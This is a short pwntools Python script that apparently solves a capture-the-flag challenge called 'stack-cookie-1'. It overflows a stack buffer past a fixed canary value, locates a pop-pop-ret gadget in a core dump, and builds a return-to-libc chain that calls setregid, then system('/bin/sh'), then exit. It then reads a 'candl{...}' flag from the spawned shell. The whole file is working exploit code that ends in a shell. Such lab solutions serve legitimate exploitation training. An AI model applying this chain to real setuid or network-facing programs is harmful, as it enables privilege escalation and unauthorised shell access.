from pwn import *
import re

context.arch = "i386"
libc_path = "/lib/i386-linux-gnu/libc.so.6"
libc_base = 0xf7dd2000


io = process('./stack-cookie-1')
pattern = b"A" * 132
pattern += p32(0xfaceb00c) # Canary
pattern += b"BBBB"          # EBP
pattern += p32(0xdeadbeef) # Crash point
io.sendline(pattern)
io.wait()
core = io.corefile

# pop, pop, ret
shellcode = b"\x5b\x5e\xc3"

# Search for the shellcode in the corefile
addr = next(core.search(shellcode))

# base + offset to find functions
libc = ELF(libc_path)
setregid_addr = libc_base + libc.symbols['setregid']
system_addr   = libc_base + libc.symbols['system']
bin_sh_addr   = libc_base + next(libc.search(b'/bin/sh'))
exit_addr     = libc_base + libc.symbols['exit']

io = process('./stack-cookie-1')

payload = b"A" * 132
payload += p32(0xfaceb00c) # canary
payload += b"B" * 4

payload += p32(setregid_addr)
payload += p32(addr)
payload += p32(40203)
payload += p32(40203)

payload += p32(system_addr)
payload += p32(exit_addr)
payload += p32(bin_sh_addr)

io.sendline(payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
